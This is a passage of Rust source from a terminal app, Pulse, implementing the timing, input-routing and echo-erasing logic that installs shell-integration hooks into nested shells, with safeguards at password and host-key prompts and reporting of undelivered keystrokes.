
/// What the phase-1 watcher should do with the settled/unsettled opener
/// (pure, so the whole gating matrix is table-testable without a PTY).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum OpenAction {
    /// Not settled yet — keep watching.
    Wait,
    /// The settled tail line demands a secret: the nested shell has not even
    /// started yet, and typing now would push our plumbing into a password
    /// prompt. Abandon (the SAME predicate `reestablish` aborts a chain on —
    /// one classifier, zero drift).
    AbortCredential,
    /// A full-screen program owns the terminal — there is no prompt to type
    /// at and our line would land inside a TUI.
    AbortAlt,
    /// typed-ssh-nested: the settled tail line is ssh's HOST-KEY
    /// confirmation (`… (yes/no/[fingerprint])?`). It is not a credential,
    /// but it is a trust decision that is the USER's alone to make — and it
    /// is the specific hazard of a typed `ssh`: the line is a question, so
    /// the shell-prompt gate would only have parked us on it for 20 s. Abort
    /// loudly instead. Anything typed here would be answered as `yes`/`no`.
    AbortHostKey,
    /// Settled and quiet, but the cursor row does not READ as a shell prompt
    /// — the nested shell is showing something else that wants keys (field
    /// case: a brand-new account whose zsh runs `zsh-newuser-install`, a
    /// full-screen menu that ate our line one keypress at a time and left the
    /// remainder strewn across the scrollback). Keep watching rather than
    /// abort: a banner or a wizard the user dismisses is followed by a real
    /// prompt, and `AbortTimeout` still bounds the wait.
    WaitForPrompt,
    /// Never settled at a prompt: the world's state is unknown.
    AbortTimeout,
    /// Settled, quiet, at an ordinary prompt: type the reader line.
    Send,
}

/// The phase-1 decision (pure). `quiet_for` = time since the journal last
/// grew, `since_armed` = time since the opener was witnessed. The credential,
/// alt-screen and prompt-shape checks all run at the SETTLED edge, where the
/// cursor row is whatever the nested world is waiting at.
///
/// `answer_pending`: the user submitted a line here and the shell has not
/// produced a byte since. On a slow link that is a long time — a whole round
/// trip — and the screen in the meantime still shows the OLD prompt, quiet
/// and prompt-shaped. Every settled-edge signal reads "go", and the reader
/// line was typed into whatever the user had just started: a `cat > notes`
/// wrote Pulse's reader and its 7KB payload into the user's file, and a
/// `sudo -v` would have taken them as its password (rig-reproduced at 600ms
/// RTT). Nothing on the screen is evidence until the shell has answered.
pub(crate) fn open_action(
    since_armed: Duration,
    quiet_for: Duration,
    tail_is_credential: bool,
    tail_is_hostkey: bool,
    alt_screen: bool,
    at_prompt: bool,
    answer_pending: bool,
) -> OpenAction {
    if since_armed >= OPEN_TIMEOUT {
        return OpenAction::AbortTimeout;
    }
    if answer_pending || quiet_for < OPEN_QUIET {
        return OpenAction::Wait;
    }
    if alt_screen {
        return OpenAction::AbortAlt;
    }
    if tail_is_credential {
        return OpenAction::AbortCredential;
    }
    if tail_is_hostkey {
        return OpenAction::AbortHostKey;
    }
    if !at_prompt {
        return OpenAction::WaitForPrompt;
    }
    OpenAction::Send
}

/// What an injection-growth tick means (pure). `AwaitQuiet` used to re-base
/// the quiescence clock and `continue` PAST `open_action`, so OPEN_TIMEOUT —
/// the only bound on a nested world that never settles — was never evaluated
/// while output kept arriving. The absolute deadline is asked FIRST now, with
/// `quiet_for = 0` and every settled-edge signal false, which can only answer
/// Wait or AbortTimeout.
pub(crate) fn growth_action(since_armed: Duration) -> OpenAction {
    open_action(since_armed, Duration::ZERO, false, false, false, false, false)
}

/// The phase-2 deadline: the floor until the link has been measured, then
/// eight measured round trips, clamped (`completion::comp_budget` — one
/// latency policy for both of Pulse's typed lanes).
pub(crate) fn echo_deadline(rtt: Option<Duration>) -> Duration {
    completion::comp_budget(rtt, ECHO_DEADLINE_MIN, ECHO_DEADLINE_MAX)
}

/// The phase-2 decision (pure): write the payload once the reader's echo has
/// demonstrably come back and settled, and ALWAYS by the deadline — a shell
/// parked in `read` must never be left waiting.
///
/// `rtt` is None until the first byte of the echo lands, and silence before
/// that proves nothing (see `ECHO_QUIET`). `vouched` = the mirror shows our
/// whole line exactly where it was typed (`erase_start_row` found it), which
/// is also what lets the erase wipe it.
pub(crate) fn echo_ready(
    since_sent: Duration,
    quiet_for: Duration,
    rtt: Option<Duration>,
    vouched: bool,
) -> bool {
    if since_sent >= echo_deadline(rtt) {
        return true;
    }
    let Some(rtt) = rtt else {
        return false;
    };
    let settle = if vouched {
        ECHO_QUIET
    } else {
        ECHO_QUIET_UNVOUCHED.max(rtt)
    };
    quiet_for >= settle
}

/// Where an injection is, as far as user input is concerned.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum InputWindow {
    /// No injection, or one past the reads (payload out, or hooked).
    Open,
    /// Phase 1: nothing typed yet.
    BeforeReader,
    /// Phase 2: the reader is typed and the payload is not — the shell is
    /// (or is about to be) parked in our `read`s.
    InReads,
    /// R12 (Astra 4): the payload is out and input held during the reads
    /// waits for the injected shell's acknowledgement (its `init`): later
    /// input queues behind it, never overtaking it.
    AwaitAck,
    /// R13 (Astra 8): the acknowledgement is still awaited, and an overflow
    /// discarded what waited for it: what follows is discarded too.
    Discarding,
    /// R13 (Astra 9): a reader whose lines were not all written — nothing
    /// is written to it.
    Quarantined,
}

/// What to do with user input that arrives now (pure).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum InputRoute {
    /// Write it now.
    Deliver,
    /// Phase 1, a SUBMITTED line (composer `SubmitCommand`, or raw bytes
    /// ending in Enter): write it, keep the injection, and wait for the
    /// shell to answer it before trusting the screen again (see
    /// `open_action`). This is the common field path — `sudo su` and then a
    /// command straight away — and abandoning would lose the integration for
    /// the whole episode.
    DeliverAwaitAnswer,
    /// Phase 1, PARTIAL typing (no Enter): a half-typed line is in the
    /// shell's buffer and our reader would be appended to THEIR command.
    /// Abandon the injection, always, and write the bytes.
    DeliverAbandon,
    /// Phase 2: HOLD the bytes and write them right after the payload. Two
    /// alternatives were wrong. Writing them now puts them between the reader
    /// and its payload, where the reader's `read`s take them as payload: the
    /// user's command never runs, the payload shifts by one line, and before
    /// the tag gate the shifted lines went straight to `eval`. Flushing the
    /// payload early, ahead of them (v0.1.14-21), keeps the order but writes
    /// the payload before its echo is proven, so on a slow link it is printed
    /// on screen (rig-reproduced: the user's command ran, under a wall of
    /// base64). Held, the payload waits for its proof and the user's bytes
    /// follow it.
    Hold,
    /// Phase 2, but the hold would outgrow `HOLD_CAP`: write the payload now
    /// (its proof is forfeit — the old flush), then everything held, then
    /// these bytes.
    FlushThenDeliver,
    /// R12: waiting for the acknowledgement, and the hold would outgrow
    /// `HOLD_CAP`: everything held and these bytes are discarded (and said)
    /// — there is no payload left to flush, and no evidence to write on.
    DiscardHeld,
}

/// The input router (pure). `held_after` = how many bytes would be held if
/// these were added.
pub(crate) fn input_route(window: InputWindow, submitted: bool, held_after: usize) -> InputRoute {
    match window {
        InputWindow::Open => InputRoute::Deliver,
        InputWindow::BeforeReader if submitted => InputRoute::DeliverAwaitAnswer,
        InputWindow::BeforeReader => InputRoute::DeliverAbandon,
        InputWindow::InReads if held_after > HOLD_CAP => InputRoute::FlushThenDeliver,
        InputWindow::InReads => InputRoute::Hold,
        InputWindow::AwaitAck if held_after > HOLD_CAP => InputRoute::DiscardHeld,
        InputWindow::AwaitAck => InputRoute::Hold,
        InputWindow::Discarding | InputWindow::Quarantined => InputRoute::DiscardHeld,
    }
}

impl Phase {
    fn input_window(&self) -> InputWindow {
        match self {
            Phase::AwaitQuiet { .. } => InputWindow::BeforeReader,
            Phase::AwaitEcho { .. } => InputWindow::InReads,
            // (Under the payload's writer hold: input cannot route here.
            // Were it ever seen, it waits like what the payload carries.)
            Phase::Payload => InputWindow::AwaitAck,
            Phase::AwaitInit { .. } | Phase::Hooked => InputWindow::Open,
            Phase::Quarantined => InputWindow::Quarantined,
        }
    }

    /// R13 (Astra 9): may a typed reader be parked in its reads, waiting
    /// for lines (the reader typed and its payload not, or a write into it
    /// that failed part-way)?
    ///
    /// R14 (Astra 4c): and while its payload is being written — removing
    /// such an EXPOSED reader requires the writer.
    fn parked(&self) -> bool {
        matches!(self, Phase::AwaitEcho { .. } | Phase::Payload | Phase::Quarantined)
    }
}

/// The injection's state machine, pure — no PTY, no locks, no clock of its
/// own — so the tests drive exactly what the pump and the input path run, on
/// a synthetic timeline. The `Core` methods are these plus locking and I/O.
impl NestHook {
    fn new(depth: usize, inj: bootstrap::NestedInjection, opener: &str, len: u64, now: Instant) -> Self {
        NestHook {
            depth,
            inj,
            phase: Phase::AwaitQuiet {
                armed: now,
                last_len: len,
                last_change: now,
                answer_from: None,
            },
            opener: opener.to_string(),
            held: Vec::new(),
            token: String::new(),
            guard: None,
            evidence: Evidence::Unknown,
            serial: NEXT_SERIAL.fetch_add(1, std::sync::atomic::Ordering::Relaxed),
            upload: None,
            waiting: AckWait::No,
            ack: None,
            acked_at: None,
            drain_mark: None,
            discard_why: reason::OVERFLOW,
            acked_gen: None,
            quarantined_at: None,
            discard_dec: KeyDec::Ground,
        }
    }

    /// R13 (Astra 8): the spawn generation this injection's shell lives in
    /// (a guarded payload's episode; an unguarded one's evidence), if known.
    fn spawn_gen(&self) -> Option<u64> {
        match (&self.guard, &self.evidence) {
            (Some(g), _) => Some(g.gen),
            (None, Evidence::Spawn(g) | Evidence::Watched(g, _)) => Some(*g),
            (None, Evidence::Unknown) => None,
        }
    }

    /// User input arrives (the caller holds the terminal's writer). Applies
    /// the route's effect on this entry and returns it; `DeliverAbandon`
    /// tells the caller to drop the entry. `len` = the journal length now.
    fn route_input(&mut self, bytes: &[u8], submitted: bool, len: Option<u64>, now: Instant) -> InputRoute {
        // R12: bytes retained past the payload for the shell's
        // acknowledgement are still in the queue — what follows them waits.
        // R13 (Astra 8): judged on the WAIT, never on the buffer's length.
        let window = match (self.phase, self.waiting) {
            (Phase::Quarantined, _) => InputWindow::Quarantined,
            (_, AckWait::Discard) => InputWindow::Discarding,
            (_, AckWait::Hold) => InputWindow::AwaitAck,
            (p, AckWait::No) => p.input_window(),
        };
        let route = input_route(window, submitted, self.held.len() + bytes.len());
        match route {
            InputRoute::DeliverAwaitAnswer => {
                if let Phase::AwaitQuiet {
                    last_len,
                    last_change,
                    answer_from,
                    ..
                } = &mut self.phase
                {
                    *answer_from = Some(len.unwrap_or(*last_len));
                    *last_change = now;
                }
            }
            InputRoute::Hold => self.held.extend_from_slice(bytes),
            InputRoute::DiscardHeld => {
                // (The caller takes what was held: it is said.)
                // The wait outlives its discarded bytes: what follows them
                // is discarded until it ends.
                if self.waiting == AckWait::Hold {
                    self.waiting = AckWait::Discard;
                    self.discard_why = reason::OVERFLOW;
                }
            }
            InputRoute::Deliver | InputRoute::DeliverAbandon | InputRoute::FlushThenDeliver => {}
        }
        route
    }

    /// The journal grew to `len`: re-base the quiescence clock for whichever
    /// phase is watching it. In phase 1 the growth may be the shell ANSWERING
    /// a line the user submitted (`answer_from`); in phase 2 the first growth
    /// is the echo coming back — both the proof and the link measurement.
    fn on_growth(&mut self, len: u64, now: Instant) {
        match &mut self.phase {
            Phase::AwaitQuiet {
                last_len,
                last_change,
                answer_from,
                ..
            } => {
                *last_len = len;
                *last_change = now;
                if answer_from.is_some_and(|from| len > from) {
                    *answer_from = None;
                }
            }
            Phase::AwaitEcho {
                sent,
                last_len,
                last_change,
                rtt,
            } => {
                *last_len = len;
                *last_change = now;
                if rtt.is_none() {
                    *rtt = Some(now.duration_since(*sent));
                }
            }
            Phase::Payload | Phase::AwaitInit { .. } | Phase::Hooked | Phase::Quarantined => {}
        }
    }

    /// Phase 1 → 2 (the caller holds the writer and types the reader right
    /// after): only if nothing changed since the pump judged the screen at
    /// journal length `seen` — no output since (`len`), and no submitted
    /// line still unanswered. None = do not type.
    fn begin_reader(&mut self, seen: u64, len: u64, now: Instant) -> Option<String> {
        match self.phase {
            Phase::AwaitQuiet {
                answer_from: None, ..
            } if len == seen => {
                self.phase = Phase::AwaitEcho {
                    sent: now,
                    last_len: len,
                    last_change: now,
                    rtt: None,
                };
                Some(self.inj.reader.clone())
            }
            _ => None,
        }
    }

    /// Phase 2, one pump tick with no growth: Some(why) when the payload
    /// should go out now. `vouched` is asked only once the echo has been seen
    /// and has gone quiet — the only moment the mirror's answer can matter.
    fn echo_due(&self, now: Instant, vouched: impl FnOnce() -> bool) -> Option<&'static str> {
        let Phase::AwaitEcho {
            sent,
            last_change,
            rtt,
            ..
        } = self.phase
        else {
            return None;
        };
        let quiet_for = now.duration_since(last_change);
        let vouched = rtt.is_some() && quiet_for >= ECHO_QUIET && vouched();
        if !echo_ready(now.duration_since(sent), quiet_for, rtt, vouched) {
            return None;
        }
        Some(match (rtt, vouched) {
            (None, _) => "no echo came back by the deadline",
            (Some(_), true) => "the reader's echo came back and settled",
            (Some(_), false) => "the reader's echo came back (the mirror does not vouch for it)",
        })
    }

    /// Phase 2, a tick WITH growth: only the absolute deadline may fire —
    /// a shell parked in our `read` must never be left waiting, however
    /// loud the output.
    fn echo_overdue(&self, now: Instant) -> bool {
        match self.phase {
            Phase::AwaitEcho { sent, rtt, .. } => {
                echo_ready(now.duration_since(sent), Duration::ZERO, rtt, false)
            }
            _ => false,
        }
    }

    /// Phase 2 → 3 (the caller holds the writer and writes, in this order,
    /// the four payload lines and then the held input): fix the erase row,
    /// move to `Payload`, and hand both over. None when the payload already
    /// went out.
    ///
    /// R14 (Astra 4b): the payload OPENS the wait for the injected shell's
    /// acknowledgement — whatever the hold's size. R13 entered it only when
    /// bytes were held, so the first chunk typed after a payload sent with
    /// an empty hold went straight through. The payload's writer ends the
    /// wait where its evidence needs none (`payload_written`).
    /// R14 (Astra 4c): `Payload` — an exposed reader — until every line is
    /// written (`payload_written`) or the write fails (quarantined).
    fn take_payload(&mut self, erase_row: Option<usize>) -> Option<([String; 4], Vec<u8>)> {
        if !matches!(self.phase, Phase::AwaitEcho { .. }) {
            return None;
        }
        self.inj.erase_row = erase_row;
        self.phase = Phase::Payload;
        self.waiting = AckWait::Hold;
        Some((self.inj.payload_lines(), std::mem::take(&mut self.held)))
    }

    /// R14 (Astra 4c): every payload line is written — the reader is no
    /// longer exposed. An acknowledgement that came back while the lines
    /// were still being written (`Payload`) already counted.
    fn payload_written(&mut self, now: Instant) {
        if matches!(self.phase, Phase::Payload) {
            self.phase = if self.ack == Some(Ack::Hooks) { Phase::Hooked } else { Phase::AwaitInit { sent: now } };
        }
    }
}

/// What became of user input handed to `Core::write_user_input`.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum Delivery {
    /// Written to the PTY now.
    Written,
    /// Held while the shell is parked in a hook injection's reads; written
    /// right after its payload (or by whatever ends the injection first).
    Held,
    /// No live session to write to.
    NoSession,
}

/// Write one typed line + Enter to an already-locked PTY writer. False when
/// any leg failed: a half-written line is worse than none, so callers abandon.
pub(super) fn write_line(w: &mut (dyn Write + Send), line: &str) -> bool {
    w.write_all(line.as_bytes()).is_ok() && w.write_all(b"\r").is_ok() && w.flush().is_ok()
}

/// The erase gate (pure): the 0-based screen row our echoed reader line
/// STARTS on, or `None` — in which case nothing is erased and the line
/// honestly stays visible.
///
/// This is the byte-exact proof that we only ever wipe our OWN output.
/// `rows` are the mirror's rows 0..=`cursor_row` verbatim (space-padded, as
/// the grid holds them). Walking UP from the cursor row, the tightest region
/// whose joined text ends with exactly our reader line is our echo — a row
/// higher would erase more than we typed, a row lower would leave part of it.
/// Requirements, all of them load-bearing:
///
///   - the joined text must END with the reader line: anything printed after
///     it means the shell moved on and the region is no longer only ours;
///   - the match is on the reader line TRIMMED (bash echoes the leading
///     space, zsh's line editor does not) and joined with NO separator, which
///     is exactly how a wrapped line lands in the grid;
///   - `None` when the line is not found in the last screenful at all — the
///     usual cause is that the top of the echo already scrolled into
///     scrollback, where an erase could never reach it anyway.
///
/// The row it returns is the row the PROMPT is on (our echo starts after the
/// prompt text on that same row). Erasing from its column 0 takes the prompt
/// with it, which is correct: the shell repaints the prompt right there, and
/// the seam reads as if nothing was typed.
pub(crate) fn erase_start_row(
    rows: &[String],
    cursor_row: usize,
    reader: &str,
) -> Option<usize> {
    let needle = reader.trim();
    if needle.is_empty() || cursor_row >= rows.len() {
        return None;
    }
    let mut joined = String::new();
    for start in (0..=cursor_row).rev() {
        joined.clear();
        for row in &rows[start..=cursor_row] {
            joined.push_str(row);
        }
        if joined.trim_end().ends_with(needle) {
            return Some(start);
        }
    }
    None
}

/// nested-shell-hooks: what the re-establish engine needs to know before it
/// types the inner-CLI resume (see `reestablish::pump_reestablish`).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum NestState {
    /// No injection for this terminal — resume immediately (v0.1.13 lane).
    Absent,
    /// An injection is armed or in flight — WAIT: resuming now would run
    /// claude in a shell that is about to be hooked, losing the attribution
    /// the whole feature exists for.
    Pending,
    /// The nested shell is hooked — resume now, and the exec hook will
    /// attribute it.
    Hooked,
}

/// TEST ONLY: overflowing chunks discarded with their hold (terminal -> bytes).
#[cfg(test)]
pub(super) static TEST_OVERFLOW_DISCARDED: parking_lot::Mutex<std::collections::BTreeMap<Uuid, usize>> = parking_lot::Mutex::new(std::collections::BTreeMap::new());

/// TEST ONLY (R12): whether the held input written right after a payload
/// was actually written (terminal -> outcome).
#[cfg(test)]
pub(super) static TEST_PAYLOAD_HELD_WRITTEN: parking_lot::Mutex<std::collections::BTreeMap<Uuid, bool>> = parking_lot::Mutex::new(std::collections::BTreeMap::new());

/// TEST ONLY: held input an injection's removal discarded (terminal -> bytes).
#[cfg(test)]
pub(super) static TEST_HELD_DISCARDED: parking_lot::Mutex<std::collections::BTreeMap<Uuid, usize>> =
    parking_lot::Mutex::new(std::collections::BTreeMap::new());

/// R12 (Opus A N4): typed bytes Pulse held for a shell and then did NOT
/// deliver (discarded on missing or ambiguous evidence, a stand-down, a
/// failed write), per terminal, not yet said. A leaf: recorded wherever the
/// discard is decided (under the writer included); said by
/// `Core::flush_undelivered_notice` once no writer is held.
///
/// R14 (Astra 14, Neon 1 R13-2, Neon 2 F1): each discard is recorded with
/// its hold EPISODE and its REASON, and published as one structured
/// `state::DiscardEvent` per flush (never a count re-parsed from a note).
static UNDELIVERED: parking_lot::Mutex<std::collections::BTreeMap<Uuid, Vec<PendingDiscard>>> = parking_lot::Mutex::new(std::collections::BTreeMap::new());

/// R14: the hold episode a discard belongs to (its `total` accumulates
/// within it; a new one starts again from zero).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(super) enum DiscardEp {
    /// One nested-hook injection (its serial).
    Inject(u64),
    /// One reattach hold window (its runtime's epoch).
    Reattach(u64),
    /// Anything else (an in-band upload's hold).
    Other,
}

/// R14: why typed input was discarded (`state::DiscardEvent::reason`).
pub(super) mod reason {
    /// No proven reader of the shell it was typed for.
    pub const UNOWNED: &str = "unowned";
    /// The shell it was typed for left before (or while) it was released.
    pub const OWNER_LEFT: &str = "owner-left";
    /// It outgrew the hold.
    pub const OVERFLOW: &str = "overflow";
    /// A reader whose write failed part-way may still be parked.
    pub const QUARANTINED: &str = "quarantined";
    /// The PTY write failed.
    pub const WRITE_FAILED: &str = "write-failed";
    /// No session (no writer) to write it to.
    pub const NO_WRITER: &str = "no-writer";
    /// A reattach window's input with no established shell.
    pub const REATTACH: &str = "reattach-unowned";
}

/// One recorded, not yet published discard.
#[derive(Debug, Clone, Copy)]
struct PendingDiscard {
    ep: DiscardEp,
    reason: &'static str,
    keys: usize,
}

/// R14: what was last published for a terminal (a leaf, like
/// `UNDELIVERED`): its serial (per terminal, +1 per event), its episode
/// and that episode's running total, and when (the hover note's age).
#[derive(Debug, Clone, Copy)]
struct PublishedDiscard {
    serial: u64,
    ep: DiscardEp,
    episode: u64,
    total: u64,
    at: Instant,
    live: bool,
}

/// R15 (Astra 11, Neon 1 F6): per terminal, its PUBLICATION SLOT: the last
/// event published, behind a lock held from the serial's allocation through
/// the status publication and its broadcast (`Core::flush_undelivered_notice`)
/// — so events reach the state, and every client, in serial order. R14
/// allocated the serial in one hold and published after it: a newer episode
/// could publish first, and the older one was then never published at all
/// (a late flush never publishes over a newer serial). The outer map is a
/// leaf; a slot is taken with NO other lock held (it is held across
/// `persist_status`: `state`, then the snapshot broadcast).
type PubSlot = std::sync::Arc<parking_lot::Mutex<Option<PublishedDiscard>>>;

static PUBLISHED: parking_lot::Mutex<std::collections::BTreeMap<Uuid, PubSlot>> = parking_lot::Mutex::new(std::collections::BTreeMap::new());

/// Terminal `id`'s publication slot (created on first use).
fn pub_slot(id: Uuid) -> PubSlot {
    PUBLISHED.lock().entry(id).or_default().clone()
}

/// R14: the source of `DiscardEvent::episode` (never reused in a run).
static NEXT_EPISODE: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(1);

/// R14 (Opus A low): how long the hover note's undelivered segment (and
/// the event) stays up. It never expired before.
pub(super) const DISCARD_TTL: Duration = Duration::from_secs(120);

/// R12 (Opus A N4): `bytes` typed for terminal `id` were not delivered.
/// R13 (B6): counted in keystrokes (`keystrokes`), never bytes. R14: with
/// no episode of its own and no specific reason (the in-band upload's).
pub(super) fn note_undelivered(id: Uuid, bytes: &[u8]) {
    note_discard(id, bytes, DiscardEp::Other, reason::UNOWNED);
}

/// R14: `bytes` typed for terminal `id` were discarded, in episode `ep`,
/// for `why`. Call it ONCE per discarded chunk (the caller that decided
/// the discard): the event's delta is the sum of what was recorded.
pub(super) fn note_discard(id: Uuid, bytes: &[u8], ep: DiscardEp, why: &'static str) {
    note_discard_keys(id, keystrokes(bytes), ep, why);
}

/// R16 (Astra 13): `n` keystrokes typed for terminal `id` were discarded
/// (counted by the caller: a known-unsent rest, `Wrote::unsent_keys`; a
/// discarding wait's chunk, on its decoder).
pub(super) fn note_discard_keys(id: Uuid, n: usize, ep: DiscardEp, why: &'static str) {
    if n == 0 {
        return;
    }
    let mut map = UNDELIVERED.lock();
    let v = map.entry(id).or_default();
    match v.last_mut() {
        // Same episode AND same reason: one event. R15 (Astra 11): another
        // reason is its own event — never merged under the first one (a
        // write failure is not "its shell was not confirmed").
        Some(last) if last.ep == ep && last.reason == why => last.keys += n,
        _ => v.push(PendingDiscard { ep, reason: why, keys: n }),
    }
}

/// R15 (Astra 11): what a write of user bytes did (`write_counted`).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(super) enum Wrote {
    /// Every byte taken and flushed.
    All,
    /// The writer failed after taking `accepted` bytes: the rest is KNOWN
    /// unsent (only that is counted as discarded).
    Failed { accepted: usize },
    /// Every byte was taken but the flush failed: delivery is UNCERTAIN —
    /// never counted as discarded (a user would retype a command that may
    /// have run), only logged.
    Unflushed,
}

impl Wrote {
    pub(super) fn ok(self) -> bool {
        self == Wrote::All
    }

    /// The part of `bytes` known not to have reached the PTY.
    pub(super) fn unsent(self, bytes: &[u8]) -> &[u8] {
        match self {
            Wrote::Failed { accepted } => bytes.get(accepted..).unwrap_or_default(),
            Wrote::All | Wrote::Unflushed => &[],
        }
    }

    /// R16 (Astra 13): the keystrokes of `bytes` known not to have reached
    /// the PTY whole — every key with a byte past what the writer took
    /// (`keys_from`: a key the cut split is not delivered, and the rest of
    /// a cut sequence never reads as characters of its own).
    pub(super) fn unsent_keys(self, bytes: &[u8]) -> usize {
        match self {
            Wrote::Failed { accepted } => keys_from(bytes, accepted),
            Wrote::All | Wrote::Unflushed => 0,
        }
    }
}

/// R15 (Astra 11): write `bytes` to a PTY writer, counting what it took
/// (`write_all` loses the count of a partial write: R14 counted the whole
/// chunk as undelivered although a prefix may have reached the shell).
pub(super) fn write_counted(w: &mut (dyn Write + Send), bytes: &[u8]) -> Wrote {
    let mut accepted = 0;
    while accepted < bytes.len() {
        match w.write(&bytes[accepted..]) {
            Ok(0) => return Wrote::Failed { accepted },
            Ok(n) => accepted += n,
            Err(e) if e.kind() == std::io::ErrorKind::Interrupted => {}
            Err(_) => return Wrote::Failed { accepted },
        }
    }
    if w.flush().is_ok() {
        Wrote::All
    } else {
        Wrote::Unflushed
    }
}

/// R15 (Opus A L2, Neon 1/2): one spawn's INGEST WATERMARK — the reader's
/// cumulative count of bytes read off the PTY, and the ingest's cumulative
/// count of bytes it has fully processed (parsed, hooks applied, journaled,
/// fanned out). `done >= m` for a read count `m` taken at a verdict proves
/// that everything read up to that verdict was processed — whatever was
/// read since. R14 asked `in_flight == 0`, which a sustained stream never
/// shows. Both counters are monotonic; the increments are `Release` and the
/// verdict's loads `Acquire`, so the ingest's state changes for the bytes
/// a mark covers (the blocks' tokens, the nested world) happen-before a
/// verdict that sees the mark reached.
#[derive(Debug, Default)]
pub(crate) struct IngestMarks {
    read: std::sync::atomic::AtomicU64,
    done: std::sync::atomic::AtomicU64,
}

impl IngestMarks {
    /// The reader read `n` bytes (BEFORE it hands them to the ingest).
    pub(crate) fn note_read(&self, n: u64) {
        self.read.fetch_add(n, std::sync::atomic::Ordering::Release);
    }

    /// The ingest finished processing `n` bytes (AFTER their effects).
    pub(crate) fn note_done(&self, n: u64) {
        self.done.fetch_add(n, std::sync::atomic::Ordering::Release);
    }

    /// (read, done) — read FIRST: `done >= read` then proves everything
    /// read by this moment processed.
    fn now(&self) -> (u64, u64) {
        let read = self.read.load(std::sync::atomic::Ordering::Acquire);
        let done = self.done.load(std::sync::atomic::Ordering::Acquire);
        (read, done)
    }
}

/// R15: the watermarks of live spawns, by (terminal, spawn generation). A
/// leaf. Weak: a spawn's reader and ingest threads own its marks (they are
/// gone once both threads ended — everything read was then processed, or
/// the pipeline died with its exit).
static INGEST_MARKS: parking_lot::Mutex<std::collections::BTreeMap<(Uuid, u64), std::sync::Weak<IngestMarks>>> =
    parking_lot::Mutex::new(std::collections::BTreeMap::new());

/// R15: the watermark of spawn `gen` of terminal `id` — created by the
/// spawn (`session::spawn_with`, before its reader can read a byte) and
/// shared by its reader and ingest threads.
pub(crate) fn ingest_marks(id: Uuid, gen: u64) -> std::sync::Arc<IngestMarks> {
    let mut map = INGEST_MARKS.lock();
    if let Some(m) = map.get(&(id, gen)).and_then(std::sync::Weak::upgrade) {
        return m;
    }
    map.retain(|_, w| w.strong_count() > 0);
    let m = std::sync::Arc::new(IngestMarks::default());
    map.insert((id, gen), std::sync::Arc::downgrade(&m));
    m
}

/// R15 (Astra 2b): terminals being DELETED. Marked first thing in the
/// deletion (`Core::nesthook_mark_closing`), before any protection (a
/// reattach hold, the nested injection) is removed: a producer that already
/// captured the terminal's writer, and gets it after the deletion removed
/// the injection, writes nothing (R14 removed the injection first: the
/// queued input then found no entry and went straight into a reader still
/// parked in its reads). A leaf; ids are never reused, so an entry stays
/// (a few bytes per deleted terminal per daemon run).
static CLOSING: parking_lot::Mutex<std::collections::BTreeSet<Uuid>> = parking_lot::Mutex::new(std::collections::BTreeSet::new());

/// R15 (Astra 2b): is terminal `id` being deleted? The cross-section
/// contract: every producer of input that captured the terminal's writer
/// asks this AFTER taking it, and writes nothing when true (B2's own
/// producers ask it inside the router's map hold, `nesthook_route_locked`).
pub(super) fn closing(id: Uuid) -> bool {
    CLOSING.lock().contains(&id)
}

/// R14, pure: the next event for a terminal whose last publication was
/// `prev` — the episode continues (its total grows) or a new one starts.
fn next_discard(prev: Option<PublishedDiscard>, p: PendingDiscard, now: Instant) -> (PublishedDiscard, crate::state::DiscardEvent) {
    let serial = prev.map_or(1, |q| q.serial + 1);
    let (episode, total) = match prev {
        Some(q) if q.ep == p.ep => (q.episode, q.total + p.keys as u64),
        _ => (NEXT_EPISODE.fetch_add(1, std::sync::atomic::Ordering::Relaxed), p.keys as u64),
    };
    let ev = crate::state::DiscardEvent { episode, serial, delta: p.keys as u64, total, reason: p.reason.to_string() };
    (PublishedDiscard { serial, ep: p.ep, episode, total, at: now, live: true }, ev)
}

/// R13 (Neon 1 F5): an effect decided under a terminal's PTY writer whose
/// rest (a log, a status line and its broadcast, a promotion's retirement)
/// must run once no writer is held. A leaf, like `UNDELIVERED`; run by
/// `Core::flush_undelivered_notice`, which every writer-holding path calls
/// after it released the writer.
#[derive(Debug)]
pub(super) enum AfterWriter {
    /// A late payload's guard failed under the writer; the upload it was a
    /// step of (if any) was already ended there (`removed`: its held bytes).
    GuardFailed { removed: Option<usize>, why: String },
    /// The user typed at the prompt before a late payload was typed; the
    /// upload it was a step of (if any) was already ended there.
    Abandoned { removed: bool },
}

static AFTER_WRITER: parking_lot::Mutex<std::collections::BTreeMap<Uuid, Vec<AfterWriter>>> =
    parking_lot::Mutex::new(std::collections::BTreeMap::new());

/// Queue `what` for terminal `id`, to run once no writer is held.
pub(super) fn after_writer(id: Uuid, what: AfterWriter) {
    AFTER_WRITER.lock().entry(id).or_default().push(what);
}

/// R12 (Opus A N4), pure: the status line for `n` undelivered keystrokes.
pub(crate) fn undelivered_note(n: usize) -> String {
    if n == 1 {
        "1 keystroke typed during setup was not delivered — Pulse could not confirm the shell it was typed for".into()
    } else {
        format!("{n} keystrokes typed during setup were not delivered — Pulse could not confirm the shell they were typed for")
    }
}

/// R16 (Astra 13), pure: the status line for `n` undelivered keystrokes,
/// for the REASON of the event it says (`state::DiscardEvent::reason`). R15
/// said "Pulse could not confirm the shell" for every reason — a failed
/// PTY write included, which the toast already told apart.
pub(crate) fn undelivered_note_for(n: usize, why: &str) -> String {
    let (head, it) = if n == 1 {
        ("1 keystroke typed during setup was not delivered".to_string(), "it")
    } else {
        (format!("{n} keystrokes typed during setup were not delivered"), "they")
    };
    match why {
        reason::WRITE_FAILED => format!("{head} — writing to the terminal failed"),
        reason::NO_WRITER => format!("{head} — the session ended before {it} could be written"),
        _ => undelivered_note(n),
    }
}

/// R12, pure: `note` with its undelivered-keystrokes part (if any) replaced
/// by the one for `n` — any other status it carries is kept in front.
/// (R16: production says it per reason, `with_undelivered_for`.)
#[cfg(test)]
pub(crate) fn with_undelivered(note: &str, n: usize) -> String {
    with_undelivered_for(note, n, reason::UNOWNED)
}

/// R16 (Astra 13): `with_undelivered`, said for reason `why`.
